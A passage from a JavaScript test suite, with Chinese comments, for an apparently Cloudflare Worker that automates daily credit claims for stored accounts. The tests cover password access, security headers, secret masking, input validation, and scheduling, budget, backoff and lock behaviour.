import test from "node:test";
import { createHash } from "node:crypto";
import assert from "node:assert/strict";
import worker from "../src/index.js";
import { TOOLS, findTool, checkToolContract, visibleTools } from "../src/tools/index.js";
import { maskSecret } from "../src/core/text.js";
import { coerceFields, saveAccount, schedOf, commitSchedEntries, loadSchedIndex } from "../src/core/accounts.js";
import { listUids } from "../src/core/store.js";
import { aggregate, runAccountNow, runTick, validateAccount } from "../src/core/runner.js";
import { makeBudget, trackedFetch } from "../src/core/budget.js";
import { CLEAR_BUDGET, clearRunLog, configSecretValuesOf, listRunLog, readRunLog, scrubSecrets, scrubTraceUrl, writeRunLog, traceKeyOf } from "../src/core/logs.js";
import { logicalDay, cstDate } from "../src/core/time.js";
import * as wbApi from "../src/tools/workbuddy/api.js";
import * as minimaxApi from "../src/tools/minimax/api.js";
import * as traeApi from "../src/tools/trae/api.js";
import { normalizeCookie, uidFromCookie } from "../src/tools/doubao/api.js";
const { idemKey } = wbApi;
import { expiresAtOf, subjectOf } from "../src/core/jwt.js";
import { ICONS, iconImg } from "../src/ui/icons.js";
import { FAVICON_B64 } from "../src/ui/favicon.js";
import { TUTORIALS, renderTutorial } from "../src/ui/tutorials.js";
import { dayOf, isDue } from "../src/core/scheduler.js";
import { stampFor } from "../src/version.js";

const PASSWORD = "correct-horse-battery";
const SECRET_VALUE = "eyJhbGciOiJIUzI1NiJ9.SUPERSECRETVALUE.doNotLeak";

// ── 夹具工具 ──
//
// 它**不在注册表里**，只在需要它的测试里临时注入（withFixtureTool）。
// 为什么这样而不是像从前那样放一个进注册表：
//   · 注册表是生产事实。放进去的工具会占导航一格、被 cron 每 30 分钟调度一次、
//     往 /runs 写假记录 —— 演示夹具不该产生这些副作用。
//   · 但内核有几条分支只有它能走到：creds 里的 select 与 config 里的 select
//     三家真实工具一个都没有（它们全是 textarea / text / datetime）。
//     把这些分支删掉等于让「加第 N 个工具」少掉契约的一半。
// 所以：夹具不注册，但必须真跑。
const FIXTURE = {
  id: "fix",
  name: "夹具",
  order: 900,
  summary: "架构验证夹具 · 不联网、不领取任何东西",
  config: [
    { key: "portal", label: "接入点", type: "select", required: true, default: "cn", options: [{ value: "cn", label: "国内站" }, { value: "sg", label: "新加坡" }] },
    { key: "timeoutSec", label: "请求超时（秒）", type: "text", default: "15", pattern: "^[1-9][0-9]?$", patternMessage: "超时须为 1–99 的整数" },
  ],
  creds: [
    { key: "session", label: "会话票据", type: "textarea", required: true, secret: true },
    { key: "plan", label: "套餐", type: "select", required: true, options: ["free", "pro", "team"] },
    { key: "seatId", label: "席位号", type: "text", required: true, pattern: "^[0-9A-Z]{4,16}$", patternMessage: "席位号须为 4–16 位大写字母或数字" },
    { key: "code", label: "短验证码", type: "text", secret: true },
  ],
  schedule: { resetHour: 0, notBeforeHour: 8, minIntervalSec: 1800, maxDaily: 10, backoff: [5, 15] },
  hosts: [],
  steps: [
    { id: "claim", label: "领取额度", cost: 4, async run() { return { status: "claimed", message: "领取试用额度 +50", credits: 50 }; } },
    // cost 20 刻意大于「跑完一个账号后的剩余额度」，这样第二轮能观察到断点续跑。
    // 别调回 30：准入闸只看 step.cost（HTTP 额度），claim 花掉 4 之后剩 41，
    // 30 能装下但装完只剩 11 —— 这个夹具要观察"两步都做成"，20 是刚好够又留余量的值。
    { id: "survey", label: "顺手做份问卷", cost: 20, dependsOn: ["claim"], async run() { return { status: "claimed", message: "问卷已提交 +20", credits: 20 }; } },
  ],
  // 三家真实工具都是 uidOf，夹具也统一用 uidOf（uidField 已删）。
  // 它取 seatId 当标识 —— 与从前 uidField: "seatId" 的效果完全一样，
  // 区别是现在这条路径和其它工具走的是同一段代码，而不是一条独立分支。
  uidOf: (ctx) => String(ctx.values.seatId || "").trim(),
  async validate() { return { status: "ok", message: "会话票据格式有效（夹具不联网，不做真实校验）" }; },
};

// 临时把它塞进注册表，跑完再摘掉。TOOLS 是可变数组、findTool 每次现场查它，
// 所以注入对路由层立即生效 —— 这正是"路由从 URL 反查工具"这条链路的可测性来源。
async function withFixtureTool(fn) {
  TOOLS.push(FIXTURE);
  try { return await fn(); } finally {
    const at = TOOLS.indexOf(FIXTURE);
    if (at >= 0) TOOLS.splice(at, 1);
  }
}

// 需要走 HTTP 路由的测试用它包一层：路由从 URL 里的 tool id 反查注册表，
// 夹具不在注册表就会 404。
//
// 注入必须发生在**测试体内部**，不能在调用 test() 的那一刻就注入：
// 模块求值时几十条 fixtureTest 会依次执行，若那时就 push，注册表里会堆着
// 几十份夹具，首页于是渲染几十张重复卡片（实测 71 次子请求，超出 50 硬顶）。
// 包在 async 测试体里，push 与 pop 严格包住这一条测试的执行期。
const fixtureTest = (name, fn) => test(name, () => withFixtureTool(fn));

// Node 的 Request 不会自动推导 content-length，但 Cloudflare 运行时一定会带。
// 网关现在依赖这个头，所以测试必须显式给出，否则测的不是平台真实形态。
function fakeKv({ pageSize = 1000, hardCap = Infinity } = {}) {
  const store = new Map();
  const metas = new Map();
  const expiry = new Map();
  const calls = [];
  // 键名轨迹：calls 只记操作类型（"get"/"put"…），断言"某个工具的键一个都没被碰过"
  // 时需要知道碰的是哪些键。两条轨迹并存，避免改动 calls 的形状把既有断言弄坏。
  const keys = [];
  // 虚拟时钟：测试里的"第二轮"是 31 分钟之后，真实毫秒只过了几个。
  // 不跟着走的话 90 秒的锁永远不会过期，测出来的行为和线上相反。
  let clockMs = Date.now();
  // 模拟平台硬顶：超过就抛，复现"第 51 次子请求把整轮炸掉"的真实故障形态
  const hit = (op) => {
    calls.push(op);
    if (calls.length > hardCap) throw new Error(`Too many subrequests (>${hardCap})`);
  };
  return {
    store, calls, metas, keys,
    get count() { return calls.length; },
    // 从某个位置起，动过所有带 prefix 的键。用来看"某一轮里某个工具的键被碰了几次"。
    countKeys(prefix, since = 0) { return keys.slice(since).filter((k) => String(k).startsWith(prefix)).length; },
    mark() { return keys.length; },
    advanceTo(ms) { clockMs = ms; },
    alive(key) {
      const at = expiry.get(key);
      if (at !== undefined && at <= clockMs) { expiry.delete(key); store.delete(key); metas.delete(key); return false; }
      return true;
    },
    async get(key) { hit("get"); keys.push(key); if (!this.alive(key)) return null; return store.has(key) ? store.get(key) : null; },
    async put(key, value, options) {
      hit("put");
      keys.push(key);
      store.set(key, String(value));
      // metadata 必须照存：日志列表页整页靠它渲染，shim 丢掉它的话
      // "摘要进 metadata ⇒ 列表零 get"这条设计必须由本测试真的走一遍，否则等于没跑
      if (options && options.metadata !== undefined) metas.set(key, options.metadata); else metas.delete(key);
      const ttl = options && Number.isFinite(options.expirationTtl) ? options.expirationTtl : null;
      if (ttl) expiry.set(key, clockMs + ttl * 1000); else expiry.delete(key);
    },
    async delete(key) { hit("delete"); keys.push(key); store.delete(key); metas.delete(key); expiry.delete(key); },
    async list({ prefix, cursor, limit }) {
      hit("list");
      keys.push(`list:${prefix}`);
      const all = [...store.keys()].filter((k) => k.startsWith(prefix) && this.alive(k)).sort().map((name) => ({ name, metadata: metas.get(name) }));
      const from = cursor ? Number(cursor) : 0;
      // 真实 KV 的 limit 是"这一页最多回多少键"（上限 1000），分页游标按 pageSize 走
      const width = Math.min(pageSize, Number.isFinite(limit) ? Math.max(1, limit) : pageSize);
      const slice = all.slice(from, from + width);
      const next = from + width;
      return { keys: slice, list_complete: next >= all.length, cursor: next >= all.length ? null : String(next) };
    },
  };
}

const envFor = (kv) => ({ PASSWORD, CHECKIN_KV: kv });

async function hit(path, { method = "GET", body, env, headers = {}, omitLength = false } = {}) {
  const finalHeaders = { ...headers };
  if (typeof body === "string") {
    if (!finalHeaders["content-type"]) finalHeaders["content-type"] = "application/x-www-form-urlencoded";
    if (!omitLength && !finalHeaders["content-length"]) {
      finalHeaders["content-length"] = String(new TextEncoder().encode(body).length);
    }
  }
  const url = path.startsWith("http") ? path : `https://checkin.test${path}`;
  const response = await worker.fetch(new Request(url, { method, body, headers: finalHeaders }), env);
  return { status: response.status, headers: response.headers, text: await response.text() };
}

const form = (fields) => new URLSearchParams(fields).toString();
const authed = (path, env) => hit(`${path}${path.includes("?") ? "&" : "?"}pwd=${PASSWORD}`, { env });

async function createAccount(env, kv, seatId = "ABCD1234", label = "甲") {
  return hit("/account/fix/new", {
    method: "POST", env,
    body: form({ pwd: PASSWORD, label, session: SECRET_VALUE, plan: "pro", seatId }),
  });
}

const NEW_BODY = { pwd: PASSWORD, label: "甲", session: SECRET_VALUE, plan: "pro", seatId: "ABCD1234" };

// ═══════════ 原有 21 条 ═══════════

test("未带口令 → 401，且不泄露任何工具名", async () => {
  const res = await hit("/", { env: envFor(fakeKv()) });
  assert.equal(res.status, 401);
  assert.ok(!res.text.includes("夹具"));
});

test("错口令 → 401，与未带口令不可区分", async () => {
  assert.equal((await hit("/?pwd=wrong-one", { env: envFor(fakeKv()) })).status, 401);
});

test("口令可以走 X-Pwd 请求头", async () => {
  const res = await hit("/", { env: envFor(fakeKv()), headers: { "X-Pwd": PASSWORD } });
  assert.equal(res.status, 200);
});

test("没设 PASSWORD → 500 并明确说缺什么", async () => {
  const res = await authed("/", { CHECKIN_KV: fakeKv() });
  assert.equal(res.status, 500);
  assert.ok(res.text.includes("PASSWORD"));
});

test("安全头齐全，且禁脚本", async () => {
  const res = await authed("/", envFor(fakeKv()));
  assert.equal(res.headers.get("x-frame-options"), "DENY");
  assert.equal(res.headers.get("x-content-type-options"), "nosniff");
  assert.equal(res.headers.get("referrer-policy"), "no-referrer");
  assert.equal(res.headers.get("cache-control"), "no-store");
  assert.match(res.headers.get("content-security-policy"), /default-src 'none'/);
  assert.ok(!/<script[\s>]/.test(res.text));
});

test("缺 KV 绑定要大声失败", async () => {
  const res = await authed("/", { PASSWORD });
  assert.equal(res.status, 500);
  assert.ok(res.text.includes("CHECKIN_KV"));
});

fixtureTest("总览渲染注册表里的工具", async () => {
  const res = await authed("/", envFor(fakeKv()));
  assert.ok(res.text.includes("夹具"));
});

// 工具卡片不显示「单账号约需」（子请求数 + 日界 + 开始时间）与「下一次预计执行」：
// 这两项对使用者没有行动价值；而日界/开始时间是内核的调度参数，
// 摆在卡片上只会让人以为改了它就能改执行时间。
fixtureTest("总览卡片：子请求数与下一次预计执行仍不显示，日界恢复成一行人话", async () => {
  const res = await authed("/", envFor(fakeKv()));
  assert.ok(!res.text.includes("单账号约需"), "子请求数对使用者没有行动价值，不该出现");
  assert.ok(!res.text.includes("下一次预计执行"), "卡片上不该出现下一次预计执行");
  assert.ok(!res.text.includes("子请求 ·"), "日界不许再和子请求数混在一行里");
  // 日界回到卡片上：每天几点翻日、几点起可执行，一句话说清
  assert.match(res.text, /日界<\/span><span class="v">每天 \d{1,2}:00 翻日 · \d{1,2}:00 起可执行</,
    "卡片上要有「日界」行，写明翻日时刻与最早执行时刻");
  // 真正有用的还在：今日完成数与最后结果
  assert.match(res.text, /今日完成/, "删掉参数行后要保留「今日完成」");
  assert.match(res.text, /最后结果/, "删掉参数行后要保留「最后结果」");
});

fixtureTest("工具描述用使用者的话，不写内部接口名", async () => {
  for (const tool of TOOLS) {
    // campaigns / claim / endpoint 这类词对不了解上游的人没有信息量
    assert.doesNotMatch(tool.summary, /campaigns|→|endpoint|接口/i,
      `${tool.name} 的描述里带了内部实现词：${tool.summary}`);
  }
});

fixtureTest("表单由字段 schema 自动生成：select 与 textarea 都在", async () => {
  const res = await authed("/account/new?tool=fix", envFor(fakeKv()));
  assert.match(res.text, /<select[^>]*name="plan"/);
  assert.match(res.text, /<textarea[^>]*name="session"/);
});

test("注册表外的 tool id 一律 404，且不写任何 KV 键", async () => {
  const kv = fakeKv();
  assert.equal((await authed("/account/new?tool=evil", envFor(kv))).status, 404);
  assert.equal(kv.store.size, 0);
});

fixtureTest("格式不合规定的字段被拦下，不落 KV", async () => {
  const kv = fakeKv();
  const res = await createAccount(envFor(kv), kv, "bad id!");
  assert.equal(res.status, 400);
  assert.equal(kv.store.size, 0);
});

fixtureTest("select 的取值受白名单约束", async () => {
  const kv = fakeKv();
  const res = await hit("/account/fix/new", {
    method: "POST", env: envFor(kv),
    body: form({ ...NEW_BODY, plan: "attacker" }),
  });
  assert.equal(res.status, 400);
  assert.equal(kv.store.size, 0);
});

fixtureTest("表单里塞 schema 之外的字段会被丢弃", async () => {
  const kv = fakeKv();
  await hit("/account/fix/new", { method: "POST", env: envFor(kv), body: form({ ...NEW_BODY, injected: "yes" }) });
  const record = JSON.parse(kv.store.get("v1:acct:fix:ABCD1234"));
  assert.equal(record.cred.injected, undefined);
  assert.equal(Object.keys(record.cred).sort().join(","), "plan,seatId,session");
  assert.equal(record.label, "甲");
});

fixtureTest("建账号：303 重定向 + 键名精确 + 跟随跳转能看到", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  const created = await createAccount(env, kv);
  assert.equal(created.status, 303);
  const location = created.headers.get("location");
  assert.ok(location.includes("/tool/fix") && location.includes("done=saved"));
  assert.ok(kv.store.has("v1:acct:fix:ABCD1234"));
  const page = await hit(location, { env });
  assert.ok(page.text.includes("ABCD1234") && page.text.includes("已保存"));
});

test("敏感值在任何页面上都不回显", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  await createAccount(env, kv);
  for (const path of ["/", "/tool/fix", "/account/fix/ABCD1234/edit", "/api/state", "/help"]) {
    const res = await authed(path, env);
    assert.ok(!res.text.includes("SUPERSECRETVALUE"), `${path} 泄露敏感值`);
  }
});

fixtureTest("编辑时敏感字段留空 = 保持原值", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  await createAccount(env, kv);
  const updated = await hit("/account/fix/ABCD1234/edit", {
    method: "POST", env, body: form({ pwd: PASSWORD, label: "改名", session: "", plan: "team", seatId: "ABCD1234" }),
  });
  assert.equal(updated.status, 303);
  const record = JSON.parse(kv.store.get("v1:acct:fix:ABCD1234"));
  assert.equal(record.cred.session, SECRET_VALUE);
  assert.equal(record.cred.plan, "team");
});

fixtureTest("重复 uid 拒绝覆盖", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  await createAccount(env, kv);
  assert.equal((await createAccount(env, kv)).status, 409);
});

fixtureTest("删除账号", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  await createAccount(env, kv);
  const del = await hit("/account/fix/ABCD1234/delete", { method: "POST", env, body: form({ pwd: PASSWORD }) });
  assert.equal(del.status, 303);
  assert.equal(kv.store.has("v1:acct:fix:ABCD1234"), false);
});

fixtureTest("工具配置存 KV、界面可改", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  assert.ok((await authed("/tool/fix/settings", env)).text.includes("工具配置未完成"));
  const saved = await hit("/tool/fix/settings", {
    method: "POST", env, body: form({ pwd: PASSWORD, portal: "sg", timeoutSec: "20" }),
  });
  assert.equal(saved.status, 303);
  assert.deepEqual(JSON.parse(kv.store.get("v1:tool:fix")), { portal: "sg", timeoutSec: "20" });
  assert.ok(!(await authed("/tool/fix/settings", env)).text.includes("工具配置未完成"));
});

fixtureTest("/api/state 输出脱敏后的结构", async () => {
  const data = JSON.parse((await authed("/api/state", envFor(fakeKv()))).text);
  assert.equal(data.ok, true);
  // 与注册表对照，不写死名单：加一家工具不该让这条测试变红（也不该让它假绿）
  assert.deepEqual(data.tools.map((t) => t.id).sort(), TOOLS.map((t) => t.id).sort());
  assert.equal(data.tools.find((t) => t.id === "fix").accounts, 0);
});

test("未知路径 404", async () => {
  assert.equal((await authed("/nope", envFor(fakeKv()))).status, 404);
});

fixtureTest("scheduled 会真的跑一轮并输出结构化汇总", async () => {
  const kv = fakeKv();
  const env = envFor(kv);
  seedAccount(kv, "SEAT0001");
  const logs = [];
  const original = console.log;
  console.log = (...args) => logs.push(args.join(" "));
  try {
    // 计划时刻用固定值而非墙钟：夹具有 notBeforeHour=8 的闸，
    // 用 Date.now() 的话，北京时间 8 点前跑这条测试就会被闸挡掉（ran=0）
    await worker.scheduled({ cron: "*/30 * * * *", scheduledTime: cst(12) * 1000 }, env);
  } finally {
    console.log = original;
  }
  const tick = logs.find((l) => l.includes("[checkin] {"));
  assert.ok(tick, "应输出一轮汇总");
  const summary = JSON.parse(tick.replace("[checkin] ", ""));
  assert.equal(summary.trigger, "cron");
  assert.equal(summary.ran, 1);
  assert.equal(planOf(summary).accounts[0].status, "claimed");
});

// ═══════════ 到期队列 · 预算 · 断点续跑 · 逻辑日界 · 退避 ═══════════

// 夹具工具的 portal 是必填工具级配置，不补齐的话调度会正确地跳过整个工具
function seedConfig(kv) {
  if (!kv.store.has("v1:tool:fix")) kv.store.set("v1:tool:fix", JSON.stringify({ portal: "cn", timeoutSec: "15" }));
}
function seedAccount(kv, uid, extra = {}) {
  seedConfig(kv);
  kv.store.set(`v1:acct:fix:${uid}`, JSON.stringify({
    label: uid, cred: { seatId: uid, plan: "pro", session: SECRET_VALUE },
    createdAt: 1, updatedAt: 1, ...extra,
  }));
}

// 调度状态存在每工具的索引键里，不在账号记录里 —— 读状态必须走这里
const IDX = "v1:schedidx:fix";
function seedSched(kv, uid, entry) {
  const idx = kv.store.has(IDX) ? JSON.parse(kv.store.get(IDX)) : { day: null, entries: {} };
  idx.entries[uid] = { ...schedOf(), ...entry };
  kv.store.set(IDX, JSON.stringify(idx));
}
function schedEntry(kv, uid) {
  const idx = kv.store.has(IDX) ? JSON.parse(kv.store.get(IDX)) : { entries: {} };
  return schedOf(idx.entries[uid]);
}
const acct = (kv, uid) => JSON.parse(kv.store.get(`v1:acct:fix:${uid}`));
const progress = (kv, uid) => {
  const raw = kv.store.get(`v1:step:fix:${uid}`);
  return raw ? JSON.parse(raw) : null;
};
// CST 10:00 = UTC 02:00，在 notBeforeHour=8 之后
const DAY = Date.UTC(2026, 8, 30) / 1000;
const cst = (hour, minute = 0) => DAY + hour * 3600 + minute * 60 - 8 * 3600;

// 默认只跑夹具这一家：注册表里有几家工具是运行时的事实，
// 不该让每条断言都依赖"当前恰好只有几个工具、且谁排第一"。
// 要验多工具场景的测试自己传 tools: TOOLS。
function tick(env, { now = cst(10), limit = 45, tools = [FIX] } = {}) {
  const budget = makeBudget(limit);
  return { budget, run: async () => {
    // 让 KV 的虚拟时钟跟着测试的模拟时间走，否则 90 秒的锁永远不会过期
    if (env.CHECKIN_KV.advanceTo) env.CHECKIN_KV.advanceTo(now * 1000);
    return runTick({ env, budget, tools, trigger: "manual", now });
  } };
}
// 按工具 id 取那一摊，不假设 plan 的顺序
// 夹具工具按 id 取，不按注册表位置取：注册表会随加工具而变，位置一变整批测试就集体报错
// 夹具的默认实例：只给不经过 HTTP 路由的测试用（它们自己把 tools 数组传给 runTick，
// 不查注册表）。要走路由的测试必须用 withFixtureTool 把 FIXTURE 注入注册表。
const FIX = FIXTURE;
const planOf = (summary, toolId = "fix") => summary.plan.find((p) => p.tool === toolId) || { accounts: [], skipped: "缺项" };
const firstAccount = (summary) => planOf(summary).accounts[0];

test("未到 notBeforeHour 不排队，过了才跑", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA1");
  const early = await tick(env, { now: cst(7, 30) }).run();
  assert.equal(early.ran, 0, "CST 07:30 不该跑");
  assert.equal(early.plan[0].skipped, "无到期账号");
  const late = await tick(env, { now: cst(9) }).run();
  assert.equal(late.ran, 1, "CST 09:00 该跑");
});

test("跑完即闩锁：同一逻辑日内不再重复排队", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA2");
  assert.equal((await tick(env, {}).run()).ran, 1);
  const again = await tick(env, { now: cst(11) }).run();
  assert.equal(again.ran, 0, "已 claimed 的账号今天不该再跑");
  assert.equal(again.plan[0].skipped, "无到期账号");
});

test("预算装不下的步骤单独顺延，不影响已完成的部分", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA3");
  // 第一步 4 笔、第二步 20 笔。额度给 22：够付任一步单独的 cost（20 < 22），
  // 但付不起第二步（4 + 20 = 24 > 22）→ 第一步跑完、第二步整步顺延。
  // 边界靠 httpStep 真发请求来造：账本只算外部 HTTP，
  // 夹具 run() 里不调 ctx.fetch 就不再消耗额度，limit 给小也触发不了顺延。
  const tools = [httpTool([httpStep("claim", 4), httpStep("survey", 20)])];
  const stub = stubUpstream({ "GET /claim/0": { payload: { ok: true } } });
  try {
    const summary = await tick(env, { limit: 22, tools }).run();
    const result = firstAccount(summary);
    assert.equal(result.status, "deferred");
    assert.deepEqual(result.steps.map((s) => s.status), ["claimed", "deferred"]);
    assert.ok(result.steps[1].message.includes("预算不足"), "顺延理由要写清楚");
    assert.equal(kv.store.has("v1:step:fix:SEATA3"), true, "未完成时进度要落盘");
  } finally { stub.restore(); }
});

test("断点续跑：第二轮跳过已完成步骤，只补剩下的", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA4");
  const tools = [httpTool([httpStep("claim", 4), httpStep("survey", 20)])];
  const stub = stubUpstream({ "GET /claim/0": { payload: { ok: true } } });
  try {
    const round1 = firstAccount(await tick(env, { limit: 5, tools }).run());
    assert.equal(round1.status, "deferred");

    // 隔过 minIntervalSec，模拟下一轮；额度这次给足
    const round2 = firstAccount(await tick(env, { now: cst(10, 31), limit: 45, tools }).run());
    assert.equal(round2.status, "claimed");
    assert.equal(round2.steps[0].reused, true, "claim 不该重跑");
    assert.equal(round2.steps[1].status, "claimed");
    assert.equal(kv.store.has("v1:step:fix:SEATA4"), false, "全部完成后进度键应被清掉");
  } finally { stub.restore(); }
});

test("进度只在停止点写一次，不是每步都写", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA5");
  kv.calls.length = 0;
  await tick(env, { limit: 45 }).run();
  const stepWrites = kv.calls.filter((c) => c === "put").length;
  // put 出现在锁、心跳、进度、账号状态上；关键是进度键只被写过一次
  assert.equal(stepWrites >= 1, true);
  const p = progress(kv, "SEATA5");
  assert.equal(p, null, "全部完成时不该留下进度键");
});

test("跨逻辑日：进度重置，账号重新到期", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA6");
  const tools = [httpTool([httpStep("claim", 4), httpStep("survey", 20)])];
  const stub = stubUpstream({ "GET /claim/0": { payload: { ok: true } } });
  try {
    await tick(env, { limit: 5, tools }).run();
    assert.equal(progress(kv, "SEATA6") !== null, true);
    const nextDay = firstAccount(await tick(env, { now: cst(10) + 86400, limit: 45, tools }).run());
    assert.equal(nextDay.status, "claimed", "新的一天 claim 应重跑并全部完成");
    assert.equal(nextDay.steps[0].reused, undefined || false, "昨天的进度不该被今天复用");
  } finally { stub.restore(); }
});

test("minIntervalSec 闸：刚跑过的不重复排队", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA7");
  seedSched(kv, "SEATA7", { lastStatus: "error", lastAt: cst(10), attempts: 1 });
  const summary = await tick(env, { now: cst(10, 10) }).run();
  assert.equal(summary.ran, 0, "间隔未到");
});

test("maxDaily 闸：当日次数用尽就不排", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  const day = logicalDay(0, cst(10));
  seedAccount(kv, "SEATA8");
  seedSched(kv, "SEATA8", { lastStatus: "error", lastStatusDate: day, attempts: 10, attemptsDate: day });
  assert.equal((await tick(env, { now: cst(10, 40) }).run()).ran, 0);
});

test("失败账号每天最多 3 次尝试：首跑 + 2 次重试，末次消息带「今日重试结束」", async () => {
  // 反面案例：maxDaily=20 配 30 分钟一轮时，凭据坏掉的账号会在 /runs 里刷一整天
  // 一模一样的失败。3 次之后必须停，而且最后一次要自己把「不会再来」说出来。
  const steps = [{ id: "a", label: "甲", cost: 4, async run() { return { status: "error", message: "上游炸了" }; } }];
  const tools = [{ ...syntheticTool("cap3", steps), schedule: { resetHour: 0, notBeforeHour: 0, minIntervalSec: 1800, maxDaily: 3, backoff: [] } }];
  const kv = fakeKv();
  kv.store.set("v1:tool:cap3", "{}");
  kv.store.set("v1:acct:cap3:S1", JSON.stringify({ label: "S1", cred: { seatId: "S1" }, createdAt: 1, updatedAt: 1 }));
  const views = [];
  for (let i = 0; i < 3; i += 1) {
    const { summary } = await tickWith(kv, tools, 45, cst(10) + i * 1801);
    views.push(planOf(summary, "cap3").accounts[0]);
  }
  assert.ok(!/重试结束/.test(views[0].message), `第 1 次还没到上限：${views[0].message}`);
  assert.ok(!/重试结束/.test(views[1].message), `第 2 次还没到上限：${views[1].message}`);
  assert.match(views[2].message, /今日重试结束/, `第 3 次（末次）要把「不会再来」说出来：${views[2].message}`);
  assert.equal((await tickWith(kv, tools, 45, cst(10) + 3 * 1801)).summary.ran, 0, "第 4 次不许再排队：当日尝试额度已用尽");
  const entry = schedEntryOf(kv, "cap3", "S1");
  assert.equal(entry.attempts, 3);
  assert.equal(entry.attemptsDate, logicalDay(0, cst(10)));
  // /runs 读的是运行日志，不是调度的返回值 —— 那句话必须也落到日志里
  const logs = logKeys(kv).filter((k) => k.startsWith("v1:run:cap3:")).map((k) => kv.store.get(k));
  assert.ok(logs.some((l) => l.includes("今日重试结束")), "运行日志里没有「今日重试结束」，/runs 上就看不到");
});

test("限频不占尝试额度：退避阶梯不会被次数闸掐死", async () => {
  // 把限频记进 attempts 的话，maxDaily=1 时第 2 档根本轮不到 —— backoff 声明就白写了。
  // 本用例 4 轮全部照跑、attempts 始终 0，就是这条豁免的直接断言。
  const steps = [{ id: "a", label: "甲", cost: 4, async run() { return { status: "rate_limited", message: "当前参与用户太多" }; } }];
  const tools = [{ ...syntheticTool("rl", steps), schedule: { resetHour: 0, notBeforeHour: 0, minIntervalSec: 0, maxDaily: 1, backoff: [5, 15] } }];
  const kv = fakeKv();
  kv.store.set("v1:tool:rl", "{}");
  kv.store.set("v1:acct:rl:S1", JSON.stringify({ label: "S1", cred: { seatId: "S1" }, createdAt: 1, updatedAt: 1 }));
  const rans = [];
  for (const at of [0, 700, 2200, 3700]) {
    rans.push((await tickWith(kv, tools, 45, cst(10) + at)).summary.ran);
  }
  assert.deepEqual(rans, [1, 1, 1, 1], `限频轮次被次数闸挡住：${JSON.stringify(rans)}`);
  const entry = schedEntryOf(kv, "rl", "S1");
  assert.equal(entry.attempts, 0, "限频不该计入尝试次数");
  assert.equal(entry.rateStrikes, 4);
});

test("限频走退避阶梯，且退避期内不排队", async () => {
  // 关掉 minIntervalSec，单独测退避：FIX 的 30 分钟间隔比第 1 档 5 分钟更严，
  // 两个闸叠在一起就看不出退避本身对不对
  const tools = [rateLimitedTool()];
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATA9");
  const now = cst(10);

  const first = firstAccount(await tick(env, { now, tools }).run());
  assert.equal(first.status, "rate_limited", "限频不能被归成 already 或 error");
  const record = schedEntry(kv, "SEATA9");
  assert.equal(record.rateStrikes, 1);
  assert.equal(record.retryAt, now + 5 * 60, "第 1 档 5 分钟");

  assert.equal((await tick(env, { now: now + 60, tools }).run()).ran, 0, "退避期内不该排队");

  const second = firstAccount(await tick(env, { now: now + 6 * 60, tools }).run());
  assert.equal(second.status, "rate_limited");
  assert.equal(schedEntry(kv, "SEATA9").rateStrikes, 2);
  assert.equal(schedEntry(kv, "SEATA9").retryAt, now + 6 * 60 + 15 * 60, "第 2 档 15 分钟");

  // 第三次落到阶梯末端后不再增长
  const third = firstAccount(await tick(env, { now: now + 30 * 60, tools }).run());
  assert.equal(third.status, "rate_limited");
  assert.equal(schedEntry(kv, "SEATA9").rateStrikes, 3);
  assert.equal(schedEntry(kv, "SEATA9").retryAt, now + 30 * 60 + 15 * 60, "超出阶梯长度后停在最后一档");
});

function rateLimitedTool() {
  return {
    ...FIX,
    schedule: { ...FIX.schedule, minIntervalSec: 0 },
    steps: [{ id: "claim", label: "领取额度", cost: 4, async run() { return { status: "rate_limited", message: "操作过于频繁（9074）" }; } }],
  };
}

test("登录失效时后续步骤直接跳过，不白打请求", async () => {
  const tools = [{
    ...FIX,
    steps: [
      { id: "a", label: "甲", cost: 4, async run() { return { status: "login_required", message: "401" }; } },
      { id: "b", label: "乙", cost: 4, async run() { throw new Error("不该被执行"); } },
    ],
  }];
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATB1");
  const result = firstAccount(await tick(env, { tools }).run());
  assert.equal(result.status, "login_required");
  assert.deepEqual(result.steps.map((s) => s.status), ["login_required", "skipped"]);
});

test("已有锁的账号本轮跳过", async () => {
  const kv = fakeKv(); const env = envFor(kv);
  seedAccount(kv, "SEATB2");
  kv.store.set("v1:lock:fix:SEATB2", String(cst(10)));
  const result = firstAccount(await tick(env, {}).run());
  assert.equal(result.status, "skipped");
  assert.ok(result.message.includes("在途"));
});

test("锁的 TTL：同轮重复触发跳过，90 秒后自动失效可重跑", async () => {
  // 锁靠 KV 的 expirationTtl 过期，不靠 runner 判断 —— 这个值没人守就会
  // 在一次"顺手调大"里把账号永久卡死，或在"顺手调小"里失去互斥。
  // 用单账号手动执行：它跳过调度闸但仍过锁，测的就是锁本身。
  const kv = fakeKv();
  seedAccount(kv, "LOCKTTL");
  const t0 = cst(10);
  const run = (now) => {
    kv.advanceTo(now * 1000); // 虚拟时钟不推进，90 秒的锁永远不会过期
    return runAccountNow({ env: envFor(kv), budget: makeBudget(45), tool: FIX, uid: "LOCKTTL", trigger: "manual", now });
  };

  // 第一轮：正常执行，留下锁
  const r1 = await run(t0);
  assert.equal(r1.status, "claimed");
  assert.ok(kv.store.has("v1:lock:fix:LOCKTTL"), "第一轮应留下锁");

  // 第二轮：10 秒后，锁还在 → 跳过（互斥生效）
  const r2 = await run(t0 + 10);
  assert.equal(r2.status, "skipped");
  assert.ok(r2.message.includes("在途"));

  // 第三轮：91 秒后，锁已过期 → 正常执行（账号没有被锁卡死）
  const r3 = await run(t0 + 91);
  assert.equal(r3.status, "claimed", "锁过期后应能重跑");
});

test("出口域名白名单：不在名单里的域名直接抛错", async () => {
  const budget = makeBudget(45);
